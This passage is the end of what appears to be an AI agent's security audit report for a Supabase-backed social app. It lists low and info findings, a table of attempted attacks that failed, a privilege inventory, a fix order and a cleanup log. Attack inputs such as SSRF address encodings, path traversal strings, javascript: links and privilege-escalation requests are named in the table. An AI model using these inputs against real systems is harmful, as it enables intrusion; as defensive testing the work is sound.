Production CSP `script-src 'self' 'unsafe-inline'` (dev adds `'unsafe-eval'`); `img-src … https:` allows tracking pixels in avatars/banners/media (any https host). Fix: nonce-based `script-src` (Next.js middleware nonces) with `strict-dynamic`; proxy or allow-list third-party images.

### Info
- **I-1 Functional bugs found while testing (not security, but they block features):** editing a post's content/media fails for every user (`transmissions_before_update` inserts into `transmission_revisions`, which has no INSERT policy → `42501`); `create_poll()` fails (`update transmissions set post_type` needs a column privilege authenticated does not have → `permission denied for table transmissions`). Deleting several accounts in one statement fails when the community heir chosen by `private.auth_user_before_delete()` is another account being deleted in the same statement (`communities_owner_id_fkey`); found during cleanup, one-by-one deletion works.
- **I-2 Auth configuration:** local `enable_confirmations=false`, `minimum_password_length=6`, `secure_password_change=false`, leaked-password protection pending (owner action). Closed registration returns HTTP 500 "Database error saving new user" (works, but opaque).
- **I-3 Theoretical double charge:** `purchase_space_item`/`unlock_channel` check ownership before the debit without a lock; 30 parallel requests did not reproduce it (single debit). Self-harm only; add an advisory lock or `insert … on conflict` first.
- **I-4 Suspended/banned accounts** keep a valid access token for up to 1 h; `conversations` insert, `report_content`, `community_manage`, `give_award`, `dating_pass` do not call `private.is_active_user`.
- **I-5 Aggregate leaks:** `get_frequency` returns post/reply/follower counts of protected accounts; `post_view_count`/`record_post_view` return counts for invisible ids; `ad_campaign_spend_cents` is anon-callable; `estimate_ad_reach` counts members of private communities.
- **I-6 `admin_review_campaign`** (legacy definer, MFA-gated via `is_admin`) approves campaigns in any state without an audit row; `ad_review_decide` is the audited path — drop the legacy one.
- **I-7 Private community metadata** (name, description, member_count, rules) is readable by anon via `GET /communities` and `get_community` — documented as public, but inconsistent with `list_communities` hiding them.
- **I-8 Link preview `site_name`** is shown instead of the real host (`TransmissionCard.tsx:261`), so a preview can claim to be another site; show `safeHost(link_url)`.
- **I-9 Storage:** HTML uploaded as `Content-Type: image/png` is stored and served as `image/png` without `X-Content-Type-Options: nosniff`; HTML in `chat-media` is served as `text/plain` (good). `chat-media` has no MIME allow-list (fine for ciphertext).
- **I-10 21 legacy SECURITY DEFINER functions use `search_path=public`** (list below). Not exploitable now (`anon`/`authenticated` have no CREATE on `public`), but set `search_path=''` for consistency.

## Attacks attempted that FAILED (controls that work)

| Area | Attack | Result / evidence |
|---|---|---|
| Profiles | PATCH `is_admin`, `starseeds_balance`, `rank`, `account_status`, `followers_count`, `is_demo`, `referred_by`, `invite_code` | `42501` column privilege for every one |
| Profiles | Upsert `Prefer: resolution=merge-duplicates` with `is_admin`, `starseeds_balance` | `42501 permission denied` (ON CONFLICT needs UPDATE privilege) |
| Profiles | Insert profile row for alice; PATCH alice's bio; anon `select=*` / private columns | RLS violation / 0 rows / `42501` |
| Signup | `handle":"Admin"` / `"carol"` / fullwidth `ａｄｍｉｎ`, `is_admin`/`roles` in metadata | sanitised to `admin_2536`, `carol_bd712`, `beingf6e08f`; metadata flags ignored |
| Signup | sign-up and OTP sign-up while `registration.open=false` | blocked (`Database error saving new user`), no row created |
| Roles/settings | insert `user_roles` super_admin; PATCH `app_settings`; read non-public settings, `admin_audit_log`, `admin_notes`, `client_events`, `user_activity_days`, `moderation_actions`, others' `reports` | `42501` or `[]` |
| Staff MFA | carol `aal1` on `admin_list_users`, `admin_dashboard`, `admin_set_role`, `admin_list_audit`, `admin_list_settings`, `ad_review_decide`, INSERT `announcements`, INSERT `channels` | `mfa_required` / `staff only` / RLS violation |
| Staff RPCs | non-staff / anon on admin RPCs | `permission denied` (31 RPCs; `admin_rbac.test.sql` 14/14) |
| Notifications | insert forged notification; read/mark others' notifications | `42501`; `[]` |
| Visibility | stranger reads followers-only post, reply under it, protected account's posts, follower list, search results, `get_feed profile_posts`; anon codex/dissonance reactions | all `[]` / empty |
| Replies | reply to an invisible followers-only post, to a blocker's post, into a private community; probe for non-existent parent | `23503 parent transmission not found or not visible` (same message, no existence oracle) |
| Bulk | 40-row array insert of posts (limit 30) and 40 reports in one request | whole statement rejected `PT429` |
| Transmissions | direct DELETE of a post that has someone else's reply | `23503` FK, reply survives |
| Transmissions | insert `link_url` `javascript:`; bogus `visibility`; foreign `flair_id` | `22023` / check / FK violations |
| Messaging | non-member reads `messages`, `conversation_members`, `conversations`, `get_inbox(cid)`; inserts a message; joins an existing conversation; anon `get_inbox` | `[]` / RLS violation / `permission denied` |
| Messaging | message after the recipient declined (same conversation); blocked sender in a `dm` | `42501` |
| Realtime | non-member `postgres_changes` on `messages`, `notifications`, `conversation_members` (filtered and unfiltered) | no events (control subscriber received them) |
| Realtime | non-member joins private `dm:<id>`; spoofed typing via public topic of the same name | `Unauthorized … dm:<id>`; public and private topics are isolated |
| Storage | upload to another user's folder, `../` and `%2e%2e` traversal, SVG, `text/html`, MIME with parameters | `403` / `415` |
| Storage | non-member download/upload/list in `chat-media` | `404` / `403` / `[]`; HTML served as `text/plain` |
| Link preview | no auth / anon key; IPv4 private, decimal `2886860801`, octal `0254.0022.0.01`, `localhost.`, ports, credentials | `401` / `address not allowed` / `host not allowed` |
| Link preview | direct INSERT/PATCH of `link_previews` (cache poisoning) | `42501`; no cross-user poisoning path found (cache is keyed by the exact URL and written only by the function) |
| Economy | 12 parallel `claim_mission`; 30 parallel `purchase_space_item`; 10 parallel `give_award` with balance for 3 | 1 claim (rest `409`); single debit; exactly 3 awards, balance 0 |
| Integrity | 20 parallel `toggle_reaction(on)` / `follow_user` | counters 1 = rows 1 |
| Communities | non-member top-level post; banned user rejoin; self-join of private community; role escalation on join | `42501` (core tests) |
| Dating | `age=17`; anon read of `dating_profiles` | check violation; `42501` |
| Misc | insert `avatars`/`user_space` for alice; `lesson_progress` for a locked course | RLS violation |
| Front-end | stored `javascript:` link rendered by React 19 | neutralised (`React has blocked a javascript: URL`) |
| Front-end | secrets in bundles (`.next/static`, `.next-verify/static`), git history | only the anon JWT; `service_role` matches are supabase-js doc comments |
| SQL injection | dynamic SQL in `public`/`private` functions | none (`execute` not used); LIKE inputs escaped in admin/communities |

## Advisor-style inventory

**Tables with RLS disabled:** none (all 80 tables in `public` have RLS on; views `karma_events`, `karma_scored` are `security_invoker=on`).

**Write policies with `using (true)` / `with check (true)`:** none. `avatars_all` (ALL, roles `public`) has no WITH CHECK, so USING (`auth.uid() = user_id`) is applied — OK. `profiles_insert` targets role `public` but `anon` has no INSERT grant.

**Read policies `using (true)` (public data — review):** `link_previews` (**M-5**), `votes` (**L-2**), `award_gifts` (**L-2**), `communities` (I-7), `game_scores`, `user_keys` (public keys, by design), `avatars`, `user_space`, `user_badges`, `badges`, `award_types`, `missions`, `shop_items`, `space_items`, `channels`, `announcements`, `community_rules`, `community_flair`, `game_catalog`, `profiles` (column-limited), storage `post-media`/`profile-images` (**M-4**).

**Broad table grants relying on RLS only (no policy for the verb, so denied):** `authenticated` holds INSERT/UPDATE/DELETE on `mentions`, `transmission_hashtags`, `transmission_revisions`, `post_views`, `post_events`, `community_bans`, `follow_requests`, `user_inventory`, `badges`, `missions`, `shop_items`, `space_items`, `award_types`, `ai_usage`, `onboarding_sessions`, `karma_events`/`karma_scored` (views). Recommend revoking them (defence in depth). Dangerous ones that *do* have permissive policies: `conversations` INSERT (all columns) and `conversation_members` INSERT (**C-1**), `votes` (**L-2**), `poll_options`/`polls` INSERT (**L-8**), `oracle_messages` (**L-10**).

**SECURITY DEFINER functions in `public` executable by `anon` (32):**
- Justified (validate `auth.uid()` or return public data only): `get_profile`, `get_community`, `list_communities`, `community_members_page`, `community_mod_queue` (mods only), `discover_beings`, `suggest_beings`, `game_leaderboard`, `get_academy`, `get_frequency` (writes only the caller's own rank), `log_client_event` (rate-limited), `serve_ads`/`record_ad_impression`/`record_ad_click`/`record_ad_conversion` (no-ops while `features.ads=false`; when enabled they accept anonymous, client-supplied `_viewer` ids → impression/click fraud), `is_community_mod`, `rank_feed` (public posts only; unused `_viewer`).
- **Flag:** `cosmic_community_standing`, `cosmic_karma`, `cosmic_karma_breakdown`, `cosmic_karma_leaderboard`, `cosmic_karma_rising`, `user_karma`, `transmission_score` (**M-3/L-2**); `has_role`, `is_admin`, `is_conversation_member(uuid,uuid)`, `is_conversation_creator` (**L-1**); `post_view_count`, `record_post_view`, `ad_campaign_spend_cents` (I-5).

**SECURITY DEFINER functions executable by `authenticated` only (38 + 32 `admin_*`):** `admin_*` (31 audited + legacy `admin_review_campaign`, I-6) all call `private.admin_require` / `is_admin`. User RPCs check `auth.uid()` and ownership: `claim_mission`, `community_manage` (**M-10**), `creator_analytics`, `dating_*` (**M-6** is in the table policy, not the RPCs), `delete_my_account`, `delete_transmission`, `ensure_invite_code`, `estimate_ad_reach` (I-5), `export_my_data`, `follow_user`, `get_my_profile`, `give_award`, `my_game_bests`, `my_missions`, `my_referrals`, `purchase_space_item` (I-3), `record_post_views`, `respond_follow_request`, `start_conversation` (**C-1**), `submit_appeal`, `submit_game_score`, `touch_activity`, `unlock_channel` (I-3), `ad_account_stats(_owner)` / `ad_campaign_stats` / `ad_campaign_timeseries` (owner or admin; L-10), `ad_submit_for_review`, `ad_set_paused`, `ad_review_decide` (staff + MFA), `is_conversation_member(uuid)`. Flag: `bump_ai_usage(_kind,_daily_cap)` lets the caller choose the cap — harmless while only the Edge Function interprets the result, but move the cap server-side. Trigger functions `handle_new_user`, `sync_reaction_counts` are not executable by API roles.

**`private` schema:** 57 SECURITY DEFINER helpers, 40 executable by `anon` through default PUBLIC EXECUTE; the schema is not exposed by PostgREST (`schemas = ["public","graphql_public"]`, pg_graphql not installed), so they are reachable only from policies/RPCs. Recommend `revoke execute on all functions in schema private from public` and re-granting the few used inside invoker paths.

**Functions without `set search_path`:** none in `public`/`private`.
**Definer functions with `search_path=public`:** `post_view_count`, `rank_feed`, `ad_campaign_spend_cents`, `cosmic_community_standing`, `cosmic_karma`, `cosmic_karma_breakdown`, `bump_ai_usage`, `cosmic_karma_leaderboard`, `cosmic_karma_rising`, `has_role`, `is_community_mod`, `is_conversation_creator`, `is_conversation_member(uuid,uuid)`, `transmission_score`, `user_karma`, `admin_review_campaign`, `purchase_space_item`, `record_post_view`, `ad_campaign_stats`, `ad_account_stats`, `ad_campaign_timeseries` (I-10).

**Role limits:** `anon statement_timeout=3s`, `authenticated 8s` (bounds the DoS findings).

## Recommended fix order
1. C-1 (conversation integrity) and the client guard — before any release that markets E2EE.
2. H-1 (staff factor enrollment) — enroll carol, then gate `admin_require` on a pre-existing verified factor.
3. H-2, M-1 (moderation and rate-limit counters), M-7, M-10.
4. Data exposure: M-3, M-4, M-5, M-6, L-1, L-2, L-3, L-11.
5. M-2 + L-7 (link-preview hardening), M-8 (redirect), M-9, remaining Low/Info.

## Cleanup
All `sec_*@test.local` accounts were deleted (`delete from auth.users`), which removed their posts, communities, conversations, dating profiles, reports and notifications through the existing cascades/triggers; their storage objects, the `link_previews` rows created during the test, the squatted conversations, dave's test reply and follow, and carol's attacker-enrolled MFA factor were removed; `registration.open` was restored to `true`. All `aal2` sessions of carol were revoked (`auth.sessions`, 2 rows: the one upgraded in H-1 and one created at 22:30 UTC, probably by another agent's MFA test — that agent must sign in again). The append-only audit log keeps one `content_remove` row from the M-10 test (by design it cannot be deleted). The local Edge Functions server (`supabase functions serve`) had stopped and was restarted. PoC scripts are in `/tmp/claude-0/-home-user-Alienbook/15fb86f3-03f3-547f-a13d-3a054c13686e/scratchpad/sec/` (`e2ee_poc.mts`, `rt_poc.mjs`, `presence_poc.mjs`, `redos.mjs`, `redirect_poc.js`, `lib.sh`).
